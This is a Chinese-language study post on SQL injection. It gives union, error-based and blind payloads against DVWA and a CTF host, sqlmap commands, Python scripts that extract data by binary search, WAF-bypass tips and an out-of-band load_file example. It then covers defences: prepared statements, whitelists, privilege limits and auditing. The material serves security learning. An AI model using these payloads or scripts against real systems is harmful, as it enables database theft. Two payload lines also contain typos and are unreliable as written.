---
title: "SQL 注入：从原理到防御"
description: "成因、联合查询、报错注入、sqlmap 用法与注入类型判断，最后落到预编译为什么能治本。"
pubDate: 2026-12-06
category: xuexi-biji
tags: ["SQL注入", "sqlmap", "报错注入", "预编译"]
draft: false
---

## 产生原因

开发者未对用户输入做严格过滤与校验,直接将内容拼接进sql语句
## 理论基础
### kali中连接数据库:

```
sudo service mysql start #开启mysql服务

sudo mysql -u root  #连接数据库
```

![图 1](/images/sql-zhuru/img-01.webp)

### 基础语句:

```
show databases;  #查看所有数据库
use 数据库名; #使用数据库
select database(); #查看当前数据库
show tables; #查看所有表
desc 表名;  #查看表结构
```

### 查询语句: 

```
1.查询所有字段:select * from users;
2.查询指定字段:select user,password from users;
3.条件查询:select * from users where user='admin'
4.逻辑与：select * from users where user='admin' and user_id=1;
5.逻辑或: select * from users where user='admin' or user_id=1;
```

### 联合查询

```
字段数必须相同:

SELECT 1, 2 FROM employees UNION SELECT 1,2 FROM managers;
```

### 特殊库 :
```
show databases
等同于:
select distinct table_schema from information_schema.tables;

```

```
show tables
等同于:
select table_name from information_schema.tables where table_schema='dvwa';
```

![图 2](/images/sql-zhuru/img-02.webp)



## 联合查询
###  恒真式注入

```
'or 1=1#
```

```
select * from users where username='$input';

输入:
'or 1=1#

变成:
SELECT * FROM users WHERE username='' or 1=1#';
```

### 查询字段数
```
1' order by 1 # -- 正常，按第1列排序
1' order by 2 # -- 正常，按第2列排序
1' order by 3 # -- 正常，按第3列排序
1' order by 4 # -- 报错（因为只有3列），说明字段数为 3
```

### mySQL数据库查询版本号与库名
```
'1 union select 1,2,3#  --找回显点
'1 unoion select 1,version(),database()# --假设回显点是2,3
```

### 获取数据库

```
' union select database(),2#

' union select schema_name,2 from information_schema.schemata#
```

### 获取表
```
' union select table_name,2 from information_schema.tables where table_schema=database()#
```

### 获取列
```
' union select colum_name,2 from information_schema.columns where table_name='users'#
```

## 获取数据

```
' union select user,password from users#
```

### 获取多列数据 --concat

```
select user,concat('password:',password,' user_id:',user_id) from dvwa.users;
```

## sqlmap的用法


```
扫描参数:
-u:扫描的目标url
--batch:自动处理提示信息
--cookie: 附加cookie参数
```

```
获取数据参数:
功能              sqlmap 参数                   说明
 
获取数据库名       `--dbs`                     枚举所有数据库
获取当前数据库     `--current-db`              查看当前使用的数据库
获取表名          `--tables`                  举指定数据库中的表
获取列名          `--columns`                 枚举指定表中的字段
获取数据          `--dump`                    导出指定表的数据
获取全部数据       `--dump-all`                尝试导出所有数据库的数


```

```
-no-cast:关闭sqlmap默认的数据类型转换机制。
-fresh-queries:忽略之前缓存的查询结果，重新获取数据。
```

```
--random-agent --绕过UA检测
```

```
sqlmap --batch -u "http://ebe01e55326c231ec6e05626.http-ctf2.dasctf.com/check.php?username=1&password=1" --random-agent -D geek -T l0ve1ysq1 -C 'id,password,username' --dump
```


![图 3](/images/sql-zhuru/img-03.webp)



## 注入类型判断

```
有数据回显            -> 联合查询注入（union）
有数据库报错回显       -> 报错注入
无回显、无报错         -> 盲注
    页面有真假差异      -> 布尔盲注
    页面完全没有差异    -> 时间盲注（或带外等其它通道）
```

同一个注入点往往可以用多种方式利用，按页面回显情况选择即可。
速度上：联合查询 > 报错注入 > 布尔盲注 > 时间盲注，越往后越慢、越不稳定。

## 报错注入

### 原理

页面不回显查询结果，但会把数据库的报错信息打印到页面上（DVWA low、部分 CTF 题都是这种情况）。
报错注入就是让 SQL 执行一个**必定报错**的函数，同时把要查的数据拼进这个函数的参数里，
数据就会作为错误信息的一部分回显出来，相当于"借报错回显数据"。

```php
// 典型场景：查询失败时直接把 mysql 错误打印出来
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
$result = mysql_query($sql) or die(mysql_error());
```

> **前提**
> 必须能在页面上看到数据库报错信息。如果程序捕获了异常、关闭了错误显示（`display_errors=Off`），
> 或者统一返回 500 错误页，报错注入就用不了，只能改用盲注。

报错函数基本是常量表达式，MySQL 在优化阶段就会求值，所以即使原查询条件一行都匹配不到也会报错
（本机 MySQL 5.7.26 实测：`username='nope' and extractvalue(...)` 依然报错）。这一点比时间盲注省心很多。

### 判断

```
1' and extractvalue(1,concat(0x7e,'test'))#
```

页面出现 `XPATH syntax error: '~test'`，就说明支持报错注入。

### 报错函数速查

| 函数 | 报错关键字 | 可用版本 | 单次带出长度（本机 5.7.26 实测） |
| --- | --- | --- | --- |
| extractvalue() | XPATH syntax error | 5.1.5+ / 8.0 / 8.4 | 约 31 个字符 |
| updatexml() | XPATH syntax error | 5.1.5+ / 8.0 / 8.4 | 约 31 个字符 |
| floor(rand(0)*2) | Duplicate entry | 5.x / 8.0 | 约 63 个字符 |
| exp() | DOUBLE value is out of range | 5.5.5+ / 8.0 | 只回显表达式，带不出数据 |
| geometrycollection() | Cannot get geometry object（老版本） | 5.5 / 5.6 | 5.7 实测只能回显表达式，不可用 |
| name_const() | Duplicate column name | 5.x | 5.7 实测不触发，不建议用 |

> **怎么选**
> 优先 `extractvalue` / `updatexml`：写法最简单，但单次最多带出约 31 个字符，数据长了要配合 `substr()` 分段。
> `floor(rand(0)*2)` 单次能带出更长的字符串（约 63 字符），但成功率受数据和版本影响。后面几个现在基本用不上，了解即可。

### extractvalue()

语法：`extractvalue(目标XML, XPath表达式)`。XPath 表达式不合法时函数报错，错误信息里会带上表达式的内容。

```
' and extractvalue(1,concat(0x7e,(select database()),0x7e))#
-- XPATH syntax error: '~dvwa~'

' and extractvalue(1,concat(0x7e,(select version()),0x7e))#
-- XPATH syntax error: '~5.7.26~'

' and extractvalue(1,concat(0x7e,(select user()),0x7e))#
' and extractvalue(1,concat(0x7e,(select @@datadir),0x7e))#
```

- `0x7e` 就是 `~`，用十六进制写法可以避免引号被过滤；`~` 只是首尾标记，方便从报错信息中截取数据。
- 长度限制：错误信息只显示 XPath 表达式的前 32 个字符，所以两端都加 `~` 时单次最多带出 30 个字符，
  只加一个 `~` 时最多 31 个（实测：`~` + 31 个字符 = 32）。
- 数据超过长度就分段读：

```
' and extractvalue(1,concat(0x7e,substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),1,30),0x7e))#

-- 第二段：substr(...,31,30)
```

### updatexml()

语法：`updatexml(目标XML, XPath表达式, 替换内容)`。和 extractvalue 一样，第二个参数写错就报
`XPATH syntax error`，利用方式完全相同，只是参数多一个。

```
' and updatexml(1,concat(0x7e,(select database()),0x7e),1)#
-- XPATH syntax error: '~dvwa~'

' and updatexml(1,concat(0x7e,substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),1,30),0x7e),1)#
```

两个函数哪个没被过滤就用哪个。

### floor(rand(0)*2)

原理：`group by` 时 MySQL 会把分组键写入临时表。写入前先算一次键值判断是否存在，
不存在则再算一次并插入；而 `rand()` 每次调用都会重新取值，同一条记录两次算出的键可能不同，
于是临时表里出现重复主键，报 `Duplicate entry`。把要查的数据和 `floor(rand(0)*2)` 一起 `concat`，
数据就会跟着这个"重复的主键"出现在报错信息里。

```
' and (select 1 from (select count(*),concat((select database()),floor(rand(0)*2))x from information_schema.tables group by x)a)#
-- Duplicate entry 'dvwa1' for key '<group_key>'
```

把注入点抛开，单独看这条 SQL：

```
select count(*), concat((select database()), floor(rand(0)*2)) x
from information_schema.tables      -- 保证结果至少 3 行
group by x;
```

要点：

- 必须用 `rand(0)`（固定种子）才稳定。`rand()` 每次结果不同，报不报错看运气；
  本机 5.7.26 实测 `rand(0)` 稳定复现，`rand(1)` 反而不报错。
- 参与 `group by` 的表至少要有 3 行记录，所以一般借 `information_schema.tables`、`information_schema.columns`。
- 外面套 `(select 1 from (...)a)` 是为了把它塞进 `and` 条件里，`a` 是派生表别名，不能省。
- 报错信息里的主键值会被截断到 64 个字符，所以单次大约能带出 63 个字符（实测 100 个字符只显示 64 个），
  比 extractvalue 长一倍；更长就配合 `substr`。

```
' and (select 1 from (select count(*),concat((select substr(group_concat(table_name),1,60) from information_schema.tables where table_schema=database()),0x7e,floor(rand(0)*2))x from information_schema.tables group by x)a)#
```

### exp() 溢出

`exp()` 的参数超过约 710 就会数值溢出，用按位取反 `~` 把字符串转成一个极大的负数，再求 exp 就会报错：

```
' and (select exp(~(select * from (select version())a)))#
-- DOUBLE value is out of range in 'exp(~((select `a`.`version()` ...)))'
```

但注意：报错信息里显示的是**表达式本身**，不是表达式的结果（本机 5.7.26 实测），
所以一般带不出数据，主要用来验证/辅助判断，实际取数据还是用前面几种。

### 其它数据库的报错注入（了解）

- MySQL：见上，日常最常见。
- MSSQL：`1 and 1=convert(int,(select @@version))`、`1/0`、`1 and 1=convert(int,(select top 1 name from sysobjects))`
- PostgreSQL：`1 and 1=cast((select version()) as int)`
- Oracle：`1 and 1=utl_inaddr.get_host_name((select banner from v$version where rownum=1))`（需要网络）

### 报错注入完整流程（DVWA 为例）

```
# 1. 读库名
' and extractvalue(1,concat(0x7e,database(),0x7e))#

# 2. 读表名：一次 30 个字符，用 substr 分段
' and extractvalue(1,concat(0x7e,substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),1,30),0x7e))#

# 3. 读列名
' and extractvalue(1,concat(0x7e,substr((select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'),1,30),0x7e))#

# 4. 读数据：0x3a 是冒号，用来分隔用户名和密码
' and extractvalue(1,concat(0x7e,substr((select group_concat(username,0x3a,password) from users),1,30),0x7e))#

# 5. 读其它信息
' and extractvalue(1,concat(0x7e,(select @@version_compile_os),0x7e))#
' and extractvalue(1,concat(0x7e,(select @@basedir),0x7e))#
```

### 常见坑

- URL 里 `#` 要编码成 `%23`，空格用 `%20` 或 `+`，`--` 后面必须有空格（写成 `--+`）。
- 闭合方式要匹配原 SQL：数字型不需要引号，字符型用 `'`，有的还要 `')`、`"`，先看报错判断。
- 报错只显示前 32 个字符，`substr` 分段时别把首尾的 `~` 算进数据里。
- 数据里有单引号/中文时，用 `hex()` 转十六进制带出来再解码。
- `extractvalue`/`updatexml` 里不能直接放多列查询，要用 `(select ...)` 包起来；取多行用 `limit` 或 `group_concat`。
- 报错被 WAF 拦时，换函数（updatexml/floor 交替）、把关键字拆开、用 `/**/` 代替空格。
- MySQL 8.0/8.4 仍然保留 extractvalue/updatexml（官方手册仍收录这两个函数），可以正常使用。

### sqlmap 跑报错注入

```
sqlmap -u "http://target/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="PHPSESSID=xxx; security=low" --batch --technique=E --dbms=mysql --dbs
sqlmap -r request.txt --batch --technique=BE --level=3 --risk=3
```

`--technique`：`E` 报错、`B` 布尔、`T` 时间、`U` 联合、`S` 堆叠、`Q` 内联查询。

## 盲注

### 原理

页面既不回显查询结果，也不回显数据库错误（或错误被统一处理），只能把要获取的信息拆成一个个
"是/否"问题，通过页面差异或响应时间一点点推断出来。速度慢，一般用脚本或 sqlmap 跑。

### 布尔盲注

原理：构造 `and 判断条件`。条件成立时页面正常（或返回数据），不成立时页面异常
（内容不同、长度不同、状态码不同、跳转不同）。

判断是否存在布尔盲注：

```
1' and 1=1#    -- 页面正常
1' and 1=2#    -- 页面异常
```

DVWA low 下，前者显示 `User ID exists in the database.`，后者显示 `User ID is MISSING from the database.`。

常用函数：

```
length(str)           字符串长度
substr(str,pos,len)   截取子串（pos 从 1 开始，mid 同义）
ascii(str)            取字符的 ASCII 码（ord 同义）
left/right(str,n)     取左/右 n 个字符
hex(str)              转十六进制
regexp / like         正则 / 模糊匹配
group_concat(...)     把多行拼成一个字符串
```

逐字符读取：

```
1' and length(database())=4#
1' and substr(database(),1,1)='d'#
1' and ascii(substr(database(),1,1))=100#
1' and ascii(substr(database(),1,1))>100#     -- 二分法：先猜一半，比逐字符递增快
```

完整流程（DVWA 库名 dvwa、表 users）：

```
# 库名长度、库名
1' and length(database())=4#
1' and ascii(substr(database(),1,1))=100#

# 表名：先取长度，再逐字符；limit 0,1 控制第几张表
1' and length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=5#
1' and ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))=117#

# 列名：0x7573657273 是 users 的十六进制，用来绕引号过滤
1' and ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name=0x7573657273 limit 0,1),1,1))=117#

# 数据：group_concat 一次把多行拼起来，再 substr 逐段读
1' and ascii(substr((select group_concat(username,0x3a,password) from users),1,1))=97#
```

二分法脚本（requests，布尔盲注通用模板）：

```python
import requests

URL = "http://127.0.0.1/dvwa/vulnerabilities/sqli/"
COOKIE = {"PHPSESSID": "你的sessionid", "security": "low"}


def check(payload):
    """页面正常返回 True，表示条件成立"""
    r = requests.get(URL, params={"id": payload, "Submit": "Submit"},
                     cookies=COOKIE, timeout=10)
    return "User ID exists in the database" in r.text


def get_int(expr, lo=0, hi=127):
    """二分法求 expr 的整数值，约 log2(范围) 次请求"""
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if check(f"1' and ({expr})>={mid}#"):
            lo = mid
        else:
            hi = mid - 1
    return lo


def get_str(sql):
    """先读长度，再逐字符读 ASCII"""
    length = get_int(f"length(({sql}))", 0, 200)
    s = ""
    for pos in range(1, length + 1):
        s += chr(get_int(f"ascii(substr(({sql}),{pos},1))", 0, 127))
        print(s)
    return s


if __name__ == "__main__":
    print(get_str("select database()"))
```

### 时间盲注

原理：页面内容、状态码完全一样，没法用真假判断，只能让数据库"卡一下"：
条件成立时 `sleep(n)` 让响应慢 n 秒，不成立时立即返回，靠响应时间推断。

判断：

```
1' and sleep(3)#        -- 响应约 3 秒说明存在时间盲注
1' and sleep(0)#        -- 对照，用来确认基线
```

常用写法：

```
1' and sleep(3)#
1' and if(1=1,sleep(3),0)#
1' and if(ascii(substr(database(),1,1))=100,sleep(3),0)#
1' and if(ascii(substr(database(),1,1))>100,sleep(3),0)#     -- 二分法
1' and if(1=1,benchmark(5000000,md5('a')),0)#               -- sleep 被过滤时用 benchmark
```

`benchmark(次数,表达式)` 让数据库把表达式算很多遍来消耗时间，本机 5.7.26 实测：
500 万次 md5 约 0.7 秒、2000 万次约 2.5 秒，机器不同差别很大，实际按基线时间调次数。

时间盲注的坑（本机 5.7.26 实测，很重要）：

- `and sleep()` 只有在 AND 左边为真时才会执行。如果原查询条件一行都匹配不到，
  `and sleep(3)` 根本不会执行（实测 74ms 直接返回），所以有时"明明注入了却没延时"。
- 同理：`id=999 and sleep(1)` 不延时；`username='nope' or sleep(1)` 约 3 秒（每行执行一次）；
  `id=1 and sleep(2)` 约 2 秒（只对上 1 行）。
- 所以要让 sleep 一定被执行：用 `or`、或让左侧条件为真、或把 sleep 放进 `if()` 的判断分支里。
- `sleep()` 受数据库负载、网络抖动影响，建议每次 2~5 秒并重复 2~3 次，结合基线判断，不要卡太紧。
- 脚本里注意把 `timeout` 设得比 sleep 大，否则请求会超时误判为"没有延时"。

时间盲注脚本（和布尔盲注同一套二分逻辑，只把判断换成耗时）：

```python
import time
import requests

URL = "http://127.0.0.1/dvwa/vulnerabilities/sqli/"
COOKIE = {"PHPSESSID": "你的sessionid", "security": "low"}
DELAY = 3


def check(payload):
    """响应时间超过 DELAY 的一半，就认为条件成立"""
    t = time.time()
    requests.get(URL, params={"id": payload, "Submit": "Submit"},
                 cookies=COOKIE, timeout=DELAY + 10)
    return time.time() - t > DELAY / 2


def get_int(expr, lo=0, hi=127):
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if check(f"1' and if(({expr})>={mid},sleep({DELAY}),0)#"):
            lo = mid
        else:
            hi = mid - 1
    return lo


def get_str(sql):
    length = get_int(f"length(({sql}))", 0, 200)
    s = ""
    for pos in range(1, length + 1):
        s += chr(get_int(f"ascii(substr(({sql}),{pos},1))", 0, 127))
        print(s)
    return s


if __name__ == "__main__":
    print(get_str("select database()"))
```

### 盲注提速技巧

- 二分法是基本操作：ASCII 0~127 最多 7 次请求就能确定一个字符。
- 先读 `length()`，再按长度逐字符读，避免读到空串死循环。
- `group_concat()` 一次拼多行，配合 `substr` 分段读，减少请求次数。
- 表、列较多时用 `limit m,1` 逐个取；库名/表名/列名都能从 `information_schema` 拿到。
- `hex()` 可以避开单引号、空格、特殊字符，也能避免中文截断问题。
- 时间盲注尽量用布尔盲注优先（能判断真假就别用 sleep），实在太慢再用 sqlmap 多线程。
- 带外通道（OOB）：MySQL 有 `FILE` 权限时可以 `load_file('\\\\攻击机\\共享\\x')` 把数据带到
  SMB/DNS，MSSQL 用 `xp_dirtree`，这类方式不走回显和延时，但 8.0 默认 `secure_file_priv` 限制较多。

### sqlmap 跑盲注

```
sqlmap -u "http://target/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="PHPSESSID=xxx; security=low" --batch --technique=B --current-db
sqlmap -u "http://target/..." --batch --technique=T --time-sec=3 --dbs
sqlmap -r request.txt --batch --technique=BT --level=3 --risk=3 --threads=5
```

## 防御措施

### 防御思路：常规防御 vs 核心方案

![图 4](/images/sql-zhuru/img-04.webp)

- **常规防御方法**：加 WAF、做输入过滤、限制数据库权限、代码层防御。这些是"外围加锁"，
  能提高门槛、降低危害，但都治标不治本，绕过手段一直在更新。
- **核心终极方案**：预编译（参数化查询）技术。把 SQL 结构与数据彻底分开，从原理上让注入的语法失效。

| 层次 | 手段 | 作用 | 局限 |
| --- | --- | --- | --- |
| 核心 | 预编译 / 参数化查询 | SQL 结构与数据分离，参数不参与语法解析 | 表名/列名/order by 等结构位无法参数化 |
| 常规 | WAF | 拦特征，挡扫描器 | 编码、注释、大小写可绕过 |
| 常规 | 输入过滤 / 校验 | 类型转换、白名单 | 黑名单易绕过；转义有宽字节等问题 |
| 常规 | 限制数据库权限 | 被注入后降低危害 | 不阻止注入本身 |
| 常规 | 代码层防御 | 统一数据访问层、错误处理 | 依赖开发规范落地 |

### 核心方案：预编译（参数化查询）

#### 原理

```sql
-- 拼接：用户输入参与 SQL 解析
SELECT * FROM users WHERE id = '1' UNION SELECT user,password FROM users';

-- 预编译：结构先编译，参数后绑定
SELECT * FROM users WHERE id = ?;
-- 参数无论内容是什么，都只作为"值"，不会变成 SQL 语法
```

数据库先把带占位符的 SQL 编译成执行计划，再把参数当纯数据传入。
所以输入 `1' or 1=1#` 只会被当成一个 id 字符串，而不是条件。

#### PHP mysqli（预处理语句）

![图 5](/images/sql-zhuru/img-05.webp)

把图里的代码补全成能直接跑的完整例子：

```php
<?php
$con1 = mysqli_connect("127.0.0.1", "root", "root", "dvwa");
if (!$con1) {
    die("连接失败: " . mysqli_connect_error());
}

$id = $_GET['id'];

// 1. 使用预处理语句
$sql = "SELECT * FROM users WHERE id = ? LIMIT 0,1";
$stmt = mysqli_prepare($con1, $sql);

// 2. 将用户输入的 $id 以参数形式绑定（强制为整型）
mysqli_stmt_bind_param($stmt, "i", $id);

// 3. 执行
mysqli_stmt_execute($stmt);
$result = mysqli_stmt_get_result($stmt);
$row = mysqli_fetch_array($result, MYSQLI_BOTH);

print_r($row);
?>
```

`bind_param` 的类型串：`i` 整型、`d` 浮点、`s` 字符串、`b` 二进制。
类型串写错不会导致注入，但会改变参数的转换方式（比如 `"i"` 会把 `1' or 1=1#` 直接转成 `1`）。

#### PDO

```php
<?php
$pdo = new PDO("mysql:host=127.0.0.1;dbname=dvwa;charset=utf8mb4", "root", "root", [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_EMULATE_PREPARES => false,   // 关闭模拟预处理，走真正的服务端预编译
]);

$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ? LIMIT 0,1");
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);
```

> `ATTR_EMULATE_PREPARES` 的默认值随版本/驱动不同，建议显式关闭。
> 模拟预处理也会做值转义、本身是安全的，但不是服务端预编译，多语句、类型处理上有差异。

#### Java / MyBatis

```java
// JDBC
String sql = "SELECT * FROM users WHERE id = ?";
PreparedStatement ps = conn.prepareStatement(sql);
ps.setInt(1, id);
ResultSet rs = ps.executeQuery();
```

```
MyBatis：  #{id}  -> PreparedStatement 占位符，安全
           ${id}  -> 字符串直接拼接，有毒，别用
```

#### Python

```python
cur.execute("SELECT * FROM users WHERE id = %s", (user_id,))   # 参数单独传
# 不要写成：cur.execute("SELECT * FROM users WHERE id = '%s'" % user_id)
```

### 预编译不是万能的：参数化不了的地方

占位符只能替换**值**，不能替换 SQL 结构。以下位置必须用白名单：

- 表名、列名、`order by`、`limit`、`group by`、`in (...)` 的个数
- 排序参数示例：

```php
$order = $_GET['order'] ?? 'id';
$allow = ['id', 'username', 'password'];
if (!in_array($order, $allow, true)) {
    $order = 'id';                // 白名单兜底
}
$sql = "SELECT * FROM users ORDER BY $order LIMIT 0,10";
```

- `LIKE` 查询：通配符和值分开

```php
$stmt = $pdo->prepare("SELECT * FROM users WHERE username LIKE CONCAT('%', ?, '%')");
$stmt->execute([$keyword]);
```

- `IN` 查询：占位符按元素个数动态拼，值仍然走参数绑定。

### 其它仍然会中招的经典场景

- **二次注入**：入库时转义了，取出来又拼进 SQL。转义只保护"当前这一次"，本质还是拼接。
- **宽字节注入**：GBK 等编码下 `%df%27` 会吃掉 `addslashes`/`mysql_real_escape_string` 加的反斜杠，
  `'` 逃逸出来。统一用 `utf8mb4` + 参数化。
- **多个注入点**：Header、Cookie、User-Agent、日志字段、API JSON 体，容易被漏掉。
- **存储过程/动态 SQL**：过程内部再用 `CONCAT` 拼 SQL 执行，同样注入。
- **ORM 原生 SQL**：Hibernate `createSQLQuery`、ThinkPHP `whereRaw`/`Db::query`、MyBatis `${}`，都是拼接口子。
- **数字型注入**：不用引号也能注入（`id=1 and 1=1`），所以"只过滤单引号"是没用的。

### 常规防御

#### 1. 加 WAF

- 拦截常见特征：`union select`、`sleep(`、`extractvalue`、`information_schema`、`--` 等。
- 只能提高门槛、挡掉扫描器和低级攻击；编码、注释、大小写、分块传参都能绕过。
- 定位：争取时间，不能依赖。

#### 2. 输入过滤 / 校验

- 优先白名单：类型、格式、长度、枚举值（`id` 只允许数字、排序字段只允许固定几个）。
- 类型转换：PHP `intval()` / `filter_var($v, FILTER_VALIDATE_INT)`；Java `Integer.parseInt`。
- 黑名单（过滤 `select`/`union`/空格）最容易被绕过，不要单独用。
- `addslashes` / `mysql_real_escape_string` 是转义、不是参数化：宽字节、数字型上下文仍失效。
- 输出侧也要处理：报错信息、数据库内容回显（顺带防 XSS 和二次注入）。

#### 3. 限制数据库权限

- 应用账号只给业务库必要的 `SELECT` / `INSERT` / `UPDATE` / `DELETE`，
  不给 `DROP`、`ALTER`、`FILE`、`SUPER`、`PROCESS`。
- 禁止 `load_file()`、`into outfile` / `into dumpfile`，防止读文件、写 webshell。
- 读写分离：查询账号只读；不同业务用不同账号；禁止跨库。
- 即使被注入，也只能拿到有限数据；但这只是降低危害，仍要配合参数化。

#### 4. 代码层防御

- 统一数据访问层 / ORM，禁止业务代码手写拼接 SQL。
- 关闭错误回显：`display_errors=Off`、统一错误页，详细错误只写日志（这样报错注入直接失效）。
- 连接串、数据库密码不进代码仓库。
- 定期代码审计 + SAST/DAST 扫描，重点看拼接点和 `order by`、`like`。

### 代码审计 / 自查清单

- 搜注入源：`$_GET`、`$_POST`、`$_REQUEST`、`$_COOKIE`、`$_SERVER`、`php://input`、框架的 `input()`/`param()`。
- 搜执行点：`mysql_query`、`mysqli_query`、`PDO::query`、`exec`/`execute`、`Db::query`、`whereRaw`、`createSQLQuery`、`sprintf` 拼 SQL。
- 看拼接：`"SELECT ... " . $var`、`"... {$var}"`、`$sql .= ...`。
- 看危险结构位：`order by $x`、`limit $x`、表名变量、`like '%$x%'`。
- 看二次注入：先 `SELECT` 出来再拼进 SQL 的流程（改密码、找回密码、评论回复等）。
- 看错误处理：是否把 `mysql_error()` / 异常堆栈输出到页面。

### 面试常问

> **预编译为什么能防 SQL 注入？**
> 预编译把 SQL 结构和数据分开：先编译带占位符的语句，参数之后才作为值传入，不再参与 SQL 语法解析，
> 所以输入里的 `'`、`union`、`--` 都只是普通字符。

> **用了预编译还有注入吗？**
> 有。表名/列名/`order by`/`limit` 不能参数化，必须白名单；二次注入、宽字节、MyBatis `${}`、
> 存储过程动态拼接、ORM 原生 SQL 仍然会中招。

> **为什么说 WAF 和输入过滤治标不治本？**
> 它们是在 SQL 之外做黑名单/特征匹配，可以被编码变形绕过；预编译是从"数据不参与解析"这个根上解决。




